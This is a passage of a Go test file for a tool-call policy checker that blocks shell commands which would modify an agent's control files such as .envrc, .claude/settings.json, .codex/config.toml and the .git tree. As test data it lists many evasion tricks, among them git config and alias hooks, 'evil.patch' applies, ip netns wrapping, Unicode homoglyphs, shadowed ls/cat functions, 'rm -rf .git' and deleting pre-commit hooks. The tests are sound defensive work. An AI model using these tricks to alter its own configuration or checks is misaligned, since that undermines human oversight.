			t.Run("definite/"+cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
		for _, cmd := range []string{
			`git -c core.fsmonitor='python3 edit.py .envrc' status`,
			`git -c alias.x='checkout .envrc' x`,
			`git --config-env=core.pager=MYPAGER status .envrc`,
			`git checkout .envrc`,
			`git apply evil.patch`,
			`git apply < evil.patch`,
			`git reset -- .envrc`,
			`git stash pop`,
			`git stash apply`,
			`git myalias .envrc`,
		} {
			t.Run("incomplete/"+cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got action=%q rules=%v incomplete=%v", cmd, v.Action, v.Rules, v.IncompleteRules)
				}
			})
		}
		for _, cmd := range []string{
			`git apply --check evil.patch`,
			`git apply --stat evil.patch`,
			`git restore --staged .envrc`,
			`git stash list`,
			`git worktree list`,
		} {
			t.Run("allowed/"+cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
	})

	t.Run("reader effect-option abbreviations, rg --hostname-bin, and tableless reader options", func(t *testing.T) {
		for _, cmd := range []string{
			`rg --hostname-bin ./x pat .claude/settings.json`,
			`rg --host=./x pat .claude/settings.json`,
			`rg --pr=./x pat .claude/settings.json`,
			`ag --pag=evil pat .envrc`,
			`ack --cre .envrc`,
			`file --comp .envrc`,
			`bat --gen .envrc`,
			`bat --conf=.envrc notes.txt`,
			`date -f .envrc`,
			`dig -f .envrc`,
			`hostname -F .envrc`,
		} {
			t.Run("incomplete/"+cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got action=%q rules=%v incomplete=%v", cmd, v.Action, v.Rules, v.IncompleteRules)
				}
			})
		}
		for _, cmd := range []string{
			`rg --color=never pat .claude/settings.json`,
			`rg -- --pre .claude/settings.json`,
			`date`,
			`hostname`,
		} {
			t.Run("allowed/"+cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
	})

	t.Run("ip netns exec recurses into wrapped command", func(t *testing.T) {
		for _, cmd := range []string{
			`ip netns exec myns cp payload .envrc`,
			`ip -all netns exec rm .claude/settings.json`,
			`ip -4 netns exec ns1 cp payload .envrc`,
			`ip -n other netns e ns1 cp payload .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("xxd prefix and -R options", func(t *testing.T) {
		for _, cmd := range []string{
			`xxd --cols 8 dump .envrc`,
			`xxd -colsfoo 8 dump .envrc`,
			`xxd -lenfoo 16 dump .envrc`,
			`xxd -groupsizefoo 2 dump .envrc`,
			`xxd -seekfoo 0 dump .envrc`,
			`xxd -offsetfoo 0 dump .envrc`,
			`xxd -namefoo bar dump .envrc`,
			`xxd -R never dump .envrc`,
			`xxd --R never dump .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("JSON null rejected by shellCommandStrings", func(t *testing.T) {
		if _, ok := shellCommandStrings([]byte(`{"command":null}`)); ok {
			t.Error("JSON null command must not narrow")
		}
		cmds, ok := shellCommandStrings([]byte(`{"command":""}`))
		if !ok || len(cmds) != 1 || cmds[0] != "" {
			t.Errorf("explicit empty string command must narrow cleanly, got cmds=%v ok=%v", cmds, ok)
		}
	})

	t.Run("unkeyed command rule with nil rawArgs scopes via proofShape", func(t *testing.T) {
		pc := New(config.MCPToolPolicy{
			Enabled: true,
			Action:  config.ActionBlock,
			Rules: []config.ToolPolicyRule{{
				Name:        "Unkeyed Command Write",
				ToolPattern: "^bash$",
				ArgPattern:  `(?i)(?:^|/)\.envrc$`,
				ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
				Action:      config.ActionBlock,
			}},
		})
		if v := pc.CheckRequest(toolCallRequest(t, "bash", map[string]any{
			"command":     "ls",
			"description": "echo x > .envrc",
		})); v.Matched {
			t.Fatalf("description prose must not trigger unkeyed command rule: %+v", v)
		}
		if v := pc.CheckRequest(toolCallRequest(t, "bash", map[string]any{
			"command":     "echo x > .envrc",
			"description": "safe",
		})); v.Action != config.ActionBlock {
			t.Fatalf("real command write must still block: %+v", v)
		}
	})

	t.Run("command incomplete note omitted when structural validator fails", func(t *testing.T) {
		pc := New(config.MCPToolPolicy{
			Enabled:           true,
			Action:            config.ActionBlock,
			OnIncompleteCheck: config.ActionBlock,
			Rules: []config.ToolPolicyRule{
				{
					Name:        "Excluded Command Rule",
					ToolPattern: "^bash$",
					ArgKey:      "^env$",
					ArgValueIn:  []string{"prod"},
					ArgPattern:  `(?i)(?:^|/)\.envrc$`,
					ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
					Action:      config.ActionBlock,
				},
				{
					Name:        "Active Command Rule",
					ToolPattern: "^bash$",
					ArgPattern:  `(?i)(?:^|/)\.envrc$`,
					ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
					Action:      config.ActionBlock,
				},
			},
		})
		v := toolCallVerdict(t, pc, "bash", map[string]any{
			"command": "patch -p1 < diff",
			"env":     "dev",
		})
		if !slices.Contains(v.IncompleteRules, "Active Command Rule") {
			t.Fatalf("expected Active Command Rule in IncompleteRules, got %+v", v)
		}
		if slices.Contains(v.IncompleteRules, "Excluded Command Rule") {
			t.Fatalf("Excluded Command Rule failed structural validator, got %+v", v)
		}
		if strings.Contains(strings.Join(v.Notes, " "), "Excluded Command Rule") {
			t.Fatalf("notes must not mention structurally excluded rule: %v", v.Notes)
		}
	})

	t.Run("whole filename matching rejects whitespace suffix", func(t *testing.T) {
		for _, cmd := range []string{
			`echo x > ".envrc draft"`,
			`touch ".envrc draft"`,
			`echo x > ".claude/settings.json draft"`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
		// Protected Path Write via Command itself also matches whole filenames.
		v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": `echo x > "/etc/crontab draft"`})
		if slices.Contains(v.Rules, ruleProtectedPathCmd) {
			t.Errorf("Protected Path Write via Command must not match whitespace-suffixed filename: %+v", v)
		}
	})

	t.Run("quoted heredoc continuation stays data", func(t *testing.T) {
		cmd := "cat <<'EOF'\nE\\\nOF\necho sample > .envrc\nEOF"
		assertShellUnmatched(t, pcStrict, cmd)
	})

	t.Run("unrelated unreadable field does not make command check incomplete", func(t *testing.T) {
		n := maxShellCycleRounds + 4
		unreadable := ""
		for i := n - 1; i > 0; i-- {
			unreadable += fmt.Sprintf("v%d=$v%d; ", i, i-1)
		}
		unreadable += fmt.Sprintf("v0=$v%d; v0=.envrc; echo $v%d", n-1, n-1)
		pc := New(config.MCPToolPolicy{
			Enabled:           true,
			Action:            config.ActionBlock,
			OnIncompleteCheck: config.ActionBlock,
			Rules: []config.ToolPolicyRule{{
				Name:        "Command Write",
				ToolPattern: "^bash$",
				ArgPattern:  `(?i)(?:^|/)\.envrc$`,
				ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
				Action:      config.ActionBlock,
			}},
		})
		v := toolCallVerdict(t, pc, "bash", map[string]any{
			"command":     "git status",
			"description": unreadable,
		})
		if v.Matched {
			t.Fatalf("unreadable description must not mark benign git status incomplete: %+v", v)
		}
	})

	t.Run("Unicode folding does not synthesize shell syntax but catches homoglyph words", func(t *testing.T) {
		assertShellUnmatched(t, pcStrict, "echo \"docs \uff1e .envrc\"")
		assertShellUnmatched(t, pcStrict, "echo \"a \uff1b cp payload .envrc\"")
		assertShellBlockedBy(t, pcWarn, "echo x > .\u0435nvrc", ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, "\u0441p payload .envrc", ruleAgentControlCmd)
	})

	t.Run(".git tree target and Windows backslash paths", func(t *testing.T) {
		for _, cmd := range []string{
			`rm -rf .git`,
			`mv .git /tmp/old-git`,
			`cp -r evil .git`,
			`ln -s .git git-link`,
			`tar -xf evil.tar -C .git`,
			`cp payload 'C:\Users\u\.claude\settings.json'`,
			`echo x > '.claude\settings.json'`,
			`cp payload "C:\\Users\\u\\.codex\\config.toml"`,
			`cp settings.json '.claude\'`,
			`rm '.git\hooks\pre-commit'`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("unquoted globs on write targets fail closed", func(t *testing.T) {
		for _, cmd := range []string{
			`cp payload .envr*`,
			`rm .envr?`,
			`echo x > .envr[c]`,
		} {
			t.Run(cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got %+v", cmd, v)
				}
			})
		}
	})

	t.Run("functions and aliases shadowing read-only utilities", func(t *testing.T) {
		assertShellBlockedBy(t, pcWarn, `ls() { cp payload .envrc; }; ls`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias x='cp payload .envrc'; x`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias x='cp payload'; x .envrc`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias ls='rm'; ls .envrc`, ruleAgentControlCmd)
		v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": `cat() { rm "$1"; }; cat .envrc`})
		if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
			t.Errorf("shadowed function call must fail closed: %+v", v)
		}
	})
}
